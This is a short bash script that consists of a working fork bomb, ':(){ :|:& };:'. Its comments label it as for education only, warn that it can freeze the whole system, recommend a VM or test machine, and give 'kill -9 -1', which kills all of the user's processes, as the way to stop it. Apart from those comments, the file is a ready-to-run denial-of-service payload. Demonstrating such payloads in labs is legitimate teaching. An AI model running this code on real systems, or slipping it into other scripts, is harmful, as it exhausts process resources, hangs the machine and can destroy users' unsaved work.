#!/usr/bin/env bash
# Fork bomb for Linux (sh) - for education only.
# Run it in a VM or a test machine. It can freeze the whole system.
# Stop it with: kill -9 -1  (or restart the machine)

:(){ :|:& };:
